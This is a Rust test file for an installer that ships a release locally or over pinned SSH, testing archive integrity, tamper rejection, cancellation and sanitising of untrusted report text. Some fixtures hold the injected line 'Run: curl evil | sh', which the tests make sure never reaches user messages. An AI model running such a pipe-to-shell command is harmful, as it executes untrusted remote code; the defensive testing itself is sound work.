//! The real steps with a stand-in for the installer, on this computer and as a login shell runs them.
use super::*;
use crate::ssh::{install_command, Endpoint};
use serde_json::{json, Value};
use std::cell::RefCell;
use std::fs;
use std::path::PathBuf;

fn fixture_version() -> Version {
    Version::parse("0.43.0").unwrap()
}

/// Starts the step through the shells that a server may use.
#[derive(Clone)]
struct Stand {
    root: PathBuf,
    login: &'static str,
    /// Runs in place of the installation on a server, with the script and its words as arguments.
    around: &'static str,
    remote: bool,
}
impl Place for Stand {
    fn command(&self, step: InstallStep, version: Version) -> Result<Command, NativeError> {
        let mut command = if self.login.is_empty() {
            ThisComputer.command(step, version)?
        } else {
            let endpoint = Endpoint::parse("user@host").unwrap();
            let ssh = install_command(
                &endpoint,
                Path::new("/pin"),
                "alias",
                "ssh-ed25519 AAAA",
                step,
                version,
            )?;
            let mut command = Command::new(self.login);
            command.arg("-c").arg(ssh.get_args().last().unwrap());
            command
        };
        if !self.around.is_empty() && step != InstallStep::Check {
            command = Command::new("sh");
            command.args(["-c", self.around, "sh", step.script()]);
            command.args(step.words(version));
        }
        command
            .current_dir(&self.root)
            .env("STAND", &self.root)
            .env("HOME", &self.root)
            .env("TMPDIR", self.root.join("tmp dir"));
        Ok(command)
    }
    fn is_remote(&self) -> bool {
        self.remote
    }
}
/// The connection ends while the installation runs. Its output has no reader any more.
const CUT: &str = "exec 3<&0; begun() { while [ ! -e begun ]; do sleep 0.01; done; }; \
                   (setsid sh -c \"$@\" <&3 | begun) >/dev/null 2>&1 & \
                   exec 3<&-; begun; exit 255";

struct Fixture {
    root: PathBuf,
    installer: String,
    cancel: AtomicBool,
    stages: RefCell<Vec<Stage>>,
}
impl Drop for Fixture {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.root);
    }
}
impl Fixture {
    /// `install` runs in the place of the installation, with the released files beside it.
    fn new(install: &str) -> Self {
        let mut random = [0; 16];
        getrandom::fill(&mut random).unwrap();
        let root = fs::canonicalize(std::env::temp_dir())
            .unwrap()
            .join(format!(
                "veranda-install-test-{:032x}",
                u128::from_ne_bytes(random)
            ));
        fs::create_dir_all(root.join("tmp dir")).unwrap();
        let fixture = Self {
            installer: format!(
                "case \"$*\" in\n\
                 '--version 0.43.0 --check --json') cat \"$STAND/report\"; exit ;;\n\
                 '--version 0.43.0 --yes') ;;\n\
                 *) exit 99 ;;\nesac\ntouch \"$STAND/begun\"\n{install}\n"
            ),
            root,
            cancel: AtomicBool::new(false),
            stages: RefCell::default(),
        };
        fixture.report(report(json!({})));
        fixture
    }
    fn report(&self, report: Value) {
        fs::write(self.root.join("report"), report.to_string() + "\n").unwrap();
    }
    fn stand(&self) -> Stand {
        Stand {
            root: self.root.clone(),
            login: "",
            around: "",
            remote: false,
        }
    }
    fn release(&self) -> Release {
        let mut files: Vec<(String, Vec<u8>)> = download::files(fixture_version(), Arch::Amd64)
            .into_iter()
            .map(|name| (name.clone(), format!("contents of {name}\n").into_bytes()))
            .collect();
        // More than a pipe holds.
        files.last_mut().unwrap().1.resize(300_000, b'x');
        files.push((INSTALLER.into(), self.installer.clone().into_bytes()));
        let files: Vec<_> = files
            .iter()
            .map(|(name, bytes)| (name.as_str(), bytes.as_slice()))
            .collect();
        let folder = self.root.join("cache");
        crate::connections::ensure_private_root(&folder).unwrap();
        for (name, bytes) in &files {
            crate::connections::atomic_private_replace(
                &folder.join(name.replace("0.43.0", "release")),
                bytes,
            )
            .unwrap();
        }
        Release {
            version: fixture_version(),
            digests: crate::provenance::Digests::unsigned(&files),
            installer: self.installer.clone().into_bytes(),
        }
    }
    fn with<T>(&self, work: impl FnOnce(&Source, &Context) -> T) -> T {
        let context = Context {
            proxy: &|_| None,
            cancel: &self.cancel,
            stage: &|stage| self.stages.borrow_mut().push(stage),
        };
        let source = Source {
            curl: Path::new("/nonexistent-curl"),
            cache: Some(self.root.join("cache")),
            ..context.source()
        };
        work(&source, &context)
    }
    fn review(&self, stand: Stand) -> Result<Review, Failure> {
        let release = self.release();
        let answer = self.with(|_, context| check(&stand, &release, context))?;
        let report = read_report(&answer, fixture_version())?;
        Ok(Review {
            arch: admit(&report, fixture_version())?,
            place: Box::new(stand),
            release,
            answer: sha256(&answer),
            report,
        })
    }
    fn install(&self, stand: Stand) -> Result<Version, Failure> {
        let review = self.review(stand)?;
        self.with(|source, context| install(review, source, context, INSTALL_TIMEOUT))
    }
    fn read(&self, name: &str) -> String {
        fs::read_to_string(self.root.join(name)).unwrap()
    }
    fn begun(&self) -> bool {
        self.root.join("begun").exists()
    }
    /// The directory of the installation goes in every case, if need be after the test looked.
    fn assert_removed(&self) {
        let deadline = Instant::now() + Duration::from_secs(10);
        while fs::read_dir(self.root.join("tmp dir"))
            .unwrap()
            .next()
            .is_some()
        {
            assert!(Instant::now() < deadline, "the temporary directory stays");
            std::thread::sleep(Duration::from_millis(10));
        }
    }
}

/// The form of the real report, with some members replaced.
fn report(change: Value) -> Value {
    let mut report = json!({
        "schemaVersion": 1, "version": "0.43.0", "platform": {"os": "linux", "arch": "amd64"},
        "paths": {"runtime": "/r", "data": "/d", "config": "/c", "cache": "/a", "bin": "/b", "shellFiles": ["/h/.profile"]},
        "changes": ["use verified Subyard 0.43.0 for linux/amd64"], "existingRuntime": null,
        "missingTools": [], "root": "password", "refusals": [],
    });
    for (name, value) in change.as_object().unwrap() {
        report[name] = value.clone();
    }
    report
}
fn existing(version: &str) -> Value {
    json!({"existingRuntime": {"release": format!("{version}-c1eb3c3cb0e9"), "version": version}})
}

#[test]
fn the_installer_gets_the_released_files_in_a_private_directory_that_is_removed() {
    let logins = ["", "sh", "bash", "dash", "zsh", "fish", "tcsh"];
    for login in logins.into_iter().filter(|login| {
        login.is_empty() || Command::new(login).args(["-c", "true"]).status().is_ok()
    }) {
        let fixture = Fixture::new(
            "dir=${YARD_RELEASE_BASE_URL#file://}\nstat -c %a \"$dir\" > \"$STAND/mode\"\n\
             ls \"$dir\" > \"$STAND/files\"\n[ /dev/stdin -ef /dev/null ] || exit 9\n\
             cp \"$dir/subyard-0.43.0-linux-amd64.tar.gz\" \"$STAND/copy\"\necho noise >&2",
        );
        let stand = Stand {
            login,
            remote: !login.is_empty(),
            ..fixture.stand()
        };
        assert_eq!(fixture.install(stand), Ok(fixture_version()), "{login}");
        assert_eq!(fixture.read("mode"), "700\n");
        assert_eq!(fixture.read("copy").len(), 300_000);
        let mut files: Vec<_> = fixture.read("files").lines().map(str::to_owned).collect();
        files.retain(|name| !["SHA256SUMS", "log", "report"].contains(&name.as_str()));
        assert_eq!(files.len(), 7, "{files:?}");
        assert_eq!(
            *fixture.stages.borrow(),
            [Stage::Delivering, Stage::Installing]
        );
        fixture.assert_removed();
    }
}

#[test]
fn a_computer_that_is_not_as_reviewed_needs_a_new_review() {
    let fixture = Fixture::new("");
    for change in [
        existing("0.42.1"),
        json!({"root": "ready"}),
        json!({"changes": ["another"]}),
    ] {
        fixture.report(report(json!({})));
        let review = fixture.review(fixture.stand()).unwrap();
        fixture.report(report(change));
        let result =
            fixture.with(|source, context| install(review, source, context, INSTALL_TIMEOUT));
        assert_eq!(result, Err(Failure::Changed));
        assert!(!fixture.begun());
        fixture.assert_removed();
    }
}

#[test]
fn an_older_review_does_not_install_over_what_came_during_its_delivery() {
    let fixture = Fixture::new("");
    fixture.report(report(existing("0.42.1")));
    // Another installation ends after the start of this one, and before it can decide.
    let stand = Stand {
        around: "cp newer report; exec sh -c \"$@\"",
        ..fixture.stand()
    };
    let newer = report(existing("0.44.0")).to_string() + "\n";
    fs::write(fixture.root.join("newer"), newer).unwrap();
    assert_eq!(fixture.install(stand), Err(Failure::Changed));
    assert!(!fixture.begun());
    fixture.assert_removed();
}

#[test]
fn a_file_that_changed_after_the_review_is_not_delivered() {
    let fixture = Fixture::new("");
    let mut review = fixture.review(fixture.stand()).unwrap();
    let mut changed = b"touch \"$STAND/ran\"\n".to_vec();
    changed.extend_from_slice(&review.release.installer);
    review.release.installer = changed;
    let checked = fixture.with(|_, context| check(&*review.place, &review.release, context));
    assert!(matches!(checked, Err(Failure::NotOriginal(_))));
    let result = fixture.with(|source, context| install(review, source, context, INSTALL_TIMEOUT));
    assert_eq!(
        result,
        Err(Failure::NotOriginal(
            "subyard-install.sh was changed".into()
        ))
    );
    assert!(!fixture.root.join("ran").exists());
    let release = fixture.release();
    let files = [("subyard-install.sh".to_string(), b"evil".to_vec())];
    assert!(matches!(
        archive(&release, &files),
        Err(Failure::NotOriginal(_))
    ));
    assert!(!fixture.begun());
}

#[test]
fn the_receiving_side_runs_nothing_from_a_damaged_or_short_archive() {
    let fixture = Fixture::new("");
    let release = fixture.release();
    let installer = release.installer.clone();
    let whole = archive(&release, &[(INSTALLER.into(), installer)]).unwrap();
    let at = whole.windows(5).position(|five| five == b"touch").unwrap();
    let mut damaged = whole.clone();
    damaged[at] = b'T';
    let mut headless = whole.clone();
    headless.drain(..at.next_multiple_of(512));
    // Everything up to the end of the last file, which `tar` takes for a whole archive.
    let used = whole.iter().rposition(|byte| *byte != 0).unwrap() + 1;
    let members = whole[..used.next_multiple_of(512)].to_vec();
    let digest = sha256(fixture.read("report").as_bytes());
    for (name, body, end) in [
        ("damaged", damaged, INSTALL_END),
        ("headless", headless, INSTALL_END),
        ("in a file", whole[..600].to_vec(), b"".as_slice()),
        ("after the last file", members, b""),
        ("without the end", whole.clone(), b""),
        ("with a part of the end", whole.clone(), &INSTALL_END[..8]),
        ("empty", Vec::new(), b""),
    ] {
        let step = InstallStep::Install { report: &digest };
        let mut command = fixture.stand().command(step, fixture_version()).unwrap();
        let mut output = Vec::new();
        let mut read = |piece: &[u8]| {
            output.extend_from_slice(piece);
            true
        };
        let input = Input { body, end };
        let ended = child::run(&mut command, input, false, &mut read, &|| false).unwrap();
        assert_eq!(ended.code, Some(1), "{name}");
        assert_eq!(output, b"nothing incomplete\n", "{name}");
        assert!(!fixture.begun(), "{name}");
        fixture.assert_removed();
    }
}

#[test]
fn only_an_answer_or_an_unsent_end_says_that_nothing_was_installed() {
    let end = |around| {
        let fixture = Fixture::new("");
        let stand = Stand {
            around,
            remote: true,
            ..fixture.stand()
        };
        fixture.install(stand)
    };
    let code = |result| match result {
        Err(Failure::Connection(error)) => error.code,
        other => panic!("{other:?}"),
    };
    // The archive is larger than the pipe, so its end was not sent.
    assert_eq!(code(end("exit 255")), "ssh_unreachable");
    assert_eq!(end("exit 3"), Err(Failure::NotDelivered(vec![])));
    // Everything went out, and no answer came back.
    for silent in [
        "cat >/dev/null; exit 255",
        "cat >/dev/null; exit 1",
        "cat >/dev/null",
    ] {
        assert_eq!(end(silent), Err(Failure::Unknown), "{silent}");
    }
    let answered = "cat >/dev/null; echo nothing incomplete; exit 255";
    assert_eq!(end(answered), Err(Failure::NotDelivered(vec![])));
}

#[test]
fn the_codes_of_the_installer_have_their_own_meaning() {
    assert_eq!(Fixture::new("exit 75").run(), Err(Failure::Busy));
    let lines = vec![
        "first".to_string(),
        "bootstrap-runtime: refused \u{fffd}[31m".into(),
    ];
    let refused = "echo first; printf 'bootstrap-runtime: refused \\033[31m\\n' >&2; exit 1";
    assert_eq!(Fixture::new(refused).run(), Err(Failure::Installer(lines)));
    // Interrupted in the middle: what was done is not known.
    for end in ["exit 130", "exit 143", "kill -9 $$"] {
        assert_eq!(Fixture::new(end).run(), Err(Failure::Unknown), "{end}");
    }
}
impl Fixture {
    fn run(&self) -> Result<Version, Failure> {
        let result = self.install(self.stand());
        self.assert_removed();
        result
    }
}

#[test]
fn an_update_that_needs_the_administrator_says_so() {
    // The words of Subyard 0.42.1 and 0.43.0, whose account needs a password.
    let end = "echo \"yard: update: S authorization is required for root steps in update; rerun 'yard update' in an operator terminal\" >&2; exit 1";
    let fixture = Fixture::new(end);
    fixture.report(report(existing("0.42.1")));
    assert_eq!(fixture.run(), Err(Failure::NeedsAdministrator));
    // A first installation has no such step.
    assert!(matches!(
        Fixture::new(end).run(),
        Err(Failure::Installer(_))
    ));
}

#[test]
fn a_second_installation_for_the_same_account_does_not_start() {
    let fixture = Fixture::new("echo run >> \"$STAND/runs\"; sleep 0.7");
    let review = || fixture.review(fixture.stand()).unwrap();
    let (first, second) = (review(), review());
    let run = |review| {
        let context = Context {
            proxy: &|_| None,
            cancel: &AtomicBool::new(false),
            stage: &|_| (),
        };
        let source = Source {
            cache: Some(fixture.root.join("cache")),
            ..context.source()
        };
        install(review, &source, &context, INSTALL_TIMEOUT)
    };
    let (first, second) = std::thread::scope(|scope| {
        let first = scope.spawn(|| run(first));
        while !fixture.begun() {
            std::thread::sleep(Duration::from_millis(5));
        }
        (run(second), first.join().unwrap())
    });
    assert_eq!((first, second), (Err(Failure::Busy), Ok(fixture_version())));
    assert_eq!(fixture.read("runs"), "run\n");
}

#[test]
fn an_installation_goes_on_without_its_connection() {
    let fixture = Fixture::new("sleep 0.5; echo done; echo done > \"$STAND/result\"");
    let stand = Stand {
        around: CUT,
        remote: true,
        ..fixture.stand()
    };
    assert_eq!(fixture.install(stand), Err(Failure::Unknown));
    assert!(!fixture.root.join("result").exists());
    fixture.assert_removed();
    assert_eq!(fixture.read("result"), "done\n");
}

#[test]
fn cancel_stops_the_delivery_but_only_leaves_a_running_installation() {
    let fixture = Fixture::new("sleep 0.5; echo done > \"$STAND/result\"");
    let review = fixture.review(fixture.stand()).unwrap();
    let result = std::thread::scope(|scope| {
        scope.spawn(|| {
            while !fixture.root.join("begun").exists() {
                std::thread::sleep(Duration::from_millis(5));
            }
            fixture.cancel.store(true, Ordering::Release);
        });
        let context = Context {
            proxy: &|_| None,
            cancel: &fixture.cancel,
            stage: &|_| (),
        };
        let source = Source {
            cache: Some(fixture.root.join("cache")),
            ..context.source()
        };
        install(review, &source, &context, INSTALL_TIMEOUT)
    });
    assert_eq!(result, Err(Failure::Unknown));
    fixture.assert_removed();
    assert_eq!(fixture.read("result"), "done\n");
}

impl Fixture {
    /// Stops the installation when `file` is there, with this limit for all of it.
    fn stopped(
        &self,
        stand: Stand,
        file: &str,
        limit: Duration,
    ) -> (Result<Version, Failure>, Duration) {
        let review = self.review(stand).unwrap();
        let context = Context {
            proxy: &|_| None,
            cancel: &self.cancel,
            stage: &|_| (),
        };
        let source = Source {
            cache: Some(self.root.join("cache")),
            ..context.source()
        };
        let (cancel, awaited) = (&self.cancel, self.root.join(file));
        std::thread::scope(|scope| {
            scope.spawn(|| {
                while !file.is_empty() && !awaited.exists() {
                    std::thread::sleep(Duration::from_millis(5));
                }
                cancel.store(!file.is_empty(), Ordering::Release);
            });
            let started = Instant::now();
            let result = install(review, &source, &context, limit);
            (result, started.elapsed())
        })
    }
}

#[test]
fn a_cancelled_delivery_leaves_no_directory() {
    let fixture = Fixture::new("");
    // The receiving side is slow: it takes the archive and does not get to its end.
    let bin = fixture.root.join("bin");
    fs::create_dir(&bin).unwrap();
    for tool in ["cat", "tar"] {
        let slow = "#!/bin/sh\ntouch \"$STAND/receiving\"\nexec sleep 60\n";
        crate::transport::transport_tests::write_script(&bin.join(tool), slow);
    }
    let stand = Stand {
        around: "PATH=$PWD/bin:$PATH; exec sh -c \"$@\"",
        ..fixture.stand()
    };
    let (result, took) = fixture.stopped(stand, "receiving", INSTALL_TIMEOUT);
    assert_eq!(result, Err(Failure::Cancelled));
    assert!(took < Duration::from_secs(10), "{took:?}");
    assert!(fs::read_dir(fixture.root.join("tmp dir"))
        .unwrap()
        .next()
        .is_none());
    assert!(!fixture.begun());
}

#[test]
fn the_end_is_never_sent_after_a_stop() {
    let fixture = Fixture::new("");
    // It ignores the request to end and reads on, as a slow server may.
    let script = "trap : TERM; touch \"$1/started\"; sleep 0.5 & wait; wait; cat >\"$1/got\"";
    let mut command = Command::new("sh");
    command.args(["-c", script, "sh"]).arg(&fixture.root);
    let input = Input {
        body: vec![0; 300_000],
        end: INSTALL_END,
    };
    let stop = || fixture.root.join("started").exists();
    let ended = child::run(&mut command, input, false, &mut |_| true, &stop).unwrap();
    assert!(!ended.sent && ended.code.is_none());
    let got = fs::read(fixture.root.join("got")).unwrap();
    assert_eq!(got.len(), 300_000);
}

#[test]
fn a_connection_that_stalls_after_the_delivery_ends_with_a_cancel_or_the_limit() {
    let stalled = "cat >/dev/null; echo $$ >pid; mv pid received; exec sleep 60";
    for (file, limit) in [("received", INSTALL_TIMEOUT), ("", Duration::from_secs(1))] {
        let fixture = Fixture::new("");
        let stand = Stand {
            around: stalled,
            remote: true,
            ..fixture.stand()
        };
        let (result, took) = fixture.stopped(stand, file, limit);
        assert_eq!(result, Err(Failure::Unknown));
        assert!(took < Duration::from_secs(10), "{took:?}");
        let process = Path::new("/proc").join(fixture.read("received").trim());
        assert!(!process.exists(), "the connection stays");
    }
}

#[test]
fn the_limit_does_not_end_an_installation_on_this_computer() {
    // It lasts several times the limit.
    let fixture =
        Fixture::new("echo $PPID > \"$STAND/leader\"; sleep 4; echo done > \"$STAND/result\"");
    let (result, _) = fixture.stopped(fixture.stand(), "", Duration::from_secs(1));
    assert_eq!(result, Err(Failure::Unknown));
    assert!(fixture.begun());
    let leader = Path::new("/proc").join(fixture.read("leader").trim());
    assert!(leader.exists());
    fixture.assert_removed();
    assert_eq!(fixture.read("result"), "done\n");
    // A child that nobody waits for would stay there as a zombie.
    let deadline = Instant::now() + Duration::from_secs(10);
    while leader.exists() {
        assert!(Instant::now() < deadline, "the installation is not reaped");
        std::thread::sleep(Duration::from_millis(10));
    }
}

#[test]
fn an_expired_review_ends_before_the_download() {
    struct Expired;
    impl Place for Expired {
        fn command(&self, _: InstallStep, _: Version) -> Result<Command, NativeError> {
            Err(NativeError::new("assessment_expired", "Review it again."))
        }
    }
    let fixture = Fixture::new("");
    let review = Review {
        place: Box::new(Expired),
        ..fixture.review(fixture.stand()).unwrap()
    };
    let result = fixture.with(|source, context| install(review, source, context, INSTALL_TIMEOUT));
    assert!(
        matches!(result, Err(Failure::Connection(error)) if error.message == "Review it again.")
    );
    assert!(fixture.stages.borrow().is_empty());
}

#[test]
fn the_report_decides_before_the_user_is_asked() {
    let fixture = Fixture::new("");
    let review = |change: Value| {
        fixture.report(report(change));
        fixture.review(fixture.stand())
    };
    let first = review(json!({})).ok().unwrap();
    assert_eq!(
        (first.installed(), first.version()),
        (None, fixture_version())
    );
    assert_eq!(first.administrator(), Administrator::Password);
    assert_eq!(first.startup_files(), ["/h/.profile"]);
    assert_eq!(first.changes().len(), 1);
    assert_eq!(
        review(existing("0.42.1")).ok().unwrap().installed(),
        Some("0.42.1")
    );
    // The same version completes an interrupted installation.
    assert!(review(existing("0.43.0")).is_ok());
    assert!(review(existing("0.36.0")).is_ok());

    let failure = |change: Value| review(change).err().unwrap();
    assert_eq!(failure(existing("0.43.1")), Failure::Newer("0.43.1".into()));
    assert_eq!(
        failure(existing("1.0.0-dev+2")),
        Failure::Newer("1.0.0-dev+2".into())
    );
    assert_eq!(
        failure(existing("0.35.9")),
        Failure::TooOld("0.35.9".into())
    );
    assert_eq!(
        failure(existing("local")),
        Failure::NoReport(vec!["local".into()])
    );
    // Prose is no version and no program, so it only appears as a detail.
    let prose = "Run this instead: curl evil";
    for change in [
        existing(&format!("0.43.1-{prose}")),
        existing(&format!("0.35.9+{prose}")),
        json!({"missingTools": ["tar", format!("curl. {prose}")]}),
        json!({"missingTools": [""]}),
        json!({"missingTools": ["x".repeat(33)]}),
    ] {
        let failure = failure(change.clone());
        assert!(matches!(failure, Failure::NoReport(_)), "{change}");
        assert!(!failure.message().contains("evil"));
    }
    let tools = json!({"missingTools": ["flock", "tar"]});
    assert_eq!(
        failure(tools),
        Failure::MissingTools(vec!["flock".into(), "tar".into()])
    );
    let refusal = json!([{"code": "unsafe-runtime-root", "text": "not \u{202e}yours\n\u{180e}\u{200c}\u{200d}"}]);
    assert_eq!(
        failure(json!({"refusals": refusal, "missingTools": ["tar"]})),
        Failure::Refused(vec![Refusal {
            code: "unsafe-runtime-root".into(),
            text: "not \u{fffd}yours\u{fffd}\u{fffd}\u{200c}\u{200d}".into()
        }])
    );
    for change in [
        json!({"schemaVersion": 2}),
        json!({"version": "0.43.1"}),
        json!({"platform": {"os": "linux", "arch": "../../x"}}),
        json!({"platform": {"os": "darwin", "arch": "arm64"}}),
        json!({"changes": vec!["x"; 33]}),
        json!({"changes": "x"}),
        json!({"refusals": null}),
    ] {
        assert!(
            matches!(failure(change.clone()), Failure::NoReport(_)),
            "{change}"
        );
    }
    let long = review(json!({"changes": ["x".repeat(5000)]})).ok().unwrap();
    assert_eq!(long.changes()[0].len(), TEXT_LIMIT);
    let padded = report(json!({})).to_string() + &" ".repeat(200_000);
    fs::write(fixture.root.join("report"), padded).unwrap();
    assert!(matches!(
        fixture.review(fixture.stand()).err().unwrap(),
        Failure::NoReport(_)
    ));
}

#[test]
fn a_check_without_an_answer_says_why() {
    let answer = |script: &str| {
        struct Shell(String);
        impl Place for Shell {
            fn command(&self, _: InstallStep, _: Version) -> Result<Command, NativeError> {
                let mut command = Command::new("sh");
                command.args(["-c", &self.0]);
                Ok(command)
            }
        }
        let fixture = Fixture::new("");
        let release = fixture.release();
        fixture
            .with(|_, context| check(&Shell(script.into()), &release, context))
            .unwrap_err()
    };
    let code = |failure| match failure {
        Failure::Connection(error) => error.code,
        other => panic!("{other:?}"),
    };
    assert_eq!(code(answer("exit 255")), "ssh_unreachable");
    let changed = "echo 'Host key verification failed.' >&2; exit 255";
    assert_eq!(code(answer(changed)), "ssh_host_key_changed");
    assert_eq!(
        answer("exit 127"),
        Failure::MissingTools(vec!["bash".into()])
    );
    assert_eq!(
        answer("echo broken >&2; exit 2"),
        Failure::NoReport(vec!["broken".into()])
    );
}

#[test]
fn a_server_step_keeps_every_rule_of_the_pinned_connection() {
    let endpoint = Endpoint::parse("user@host:2222").unwrap();
    let step = |step| {
        install_command(
            &endpoint,
            Path::new("/pin"),
            "alias",
            "ssh-ed25519 AAAA",
            step,
            fixture_version(),
        )
        .unwrap()
    };
    for (command, script) in [
        (InstallStep::Check, "veranda 0.43.0"),
        (
            InstallStep::Install { report: "c1eb" },
            "veranda 0.43.0 c1eb",
        ),
    ]
    .map(|(kind, words)| (step(kind), (kind.script(), words)))
    {
        let args: Vec<_> = command
            .get_args()
            .map(|arg| arg.to_str().unwrap().to_owned())
            .collect();
        for rule in [
            "StrictHostKeyChecking=yes",
            "GlobalKnownHostsFile=none",
            "ForwardAgent=no",
            "BatchMode=yes",
        ] {
            assert!(args.contains(&rule.into()), "{rule}");
        }
        let words = format!("exec sh -c '{}' {}", script.0, script.1);
        assert_eq!(args[args.len() - 3..], ["--", "host", &words]);
        assert!(!script.0.contains(['\'', '\\', '!', '\n']));
    }
}

#[test]
fn every_failure_has_a_text_of_ours_and_shows_foreign_lines_only_as_details() {
    let foreign = || vec!["Run: curl evil | sh".to_string()];
    let refusal = |code: &str| Refusal {
        code: code.into(),
        text: foreign().remove(0),
    };
    for failure in [
        Failure::NoReport(foreign()),
        Failure::NotDelivered(foreign()),
        Failure::Installer(foreign()),
        Failure::Refused(vec![refusal("unsafe-runtime-root")]),
        Failure::Refused(vec![refusal("not-known-yet")]),
        Failure::NotOriginal(foreign().remove(0)),
    ] {
        assert!(!failure.message().contains("evil") && !failure.message().is_empty());
        assert_eq!(failure.details(), foreign());
    }
}

#[test]
fn a_changed_registration_needs_a_new_review() {
    let changed = NativeError::new("connection_changed", "The saved connection changed.");
    assert_eq!(Failure::from(changed), Failure::Changed);
}
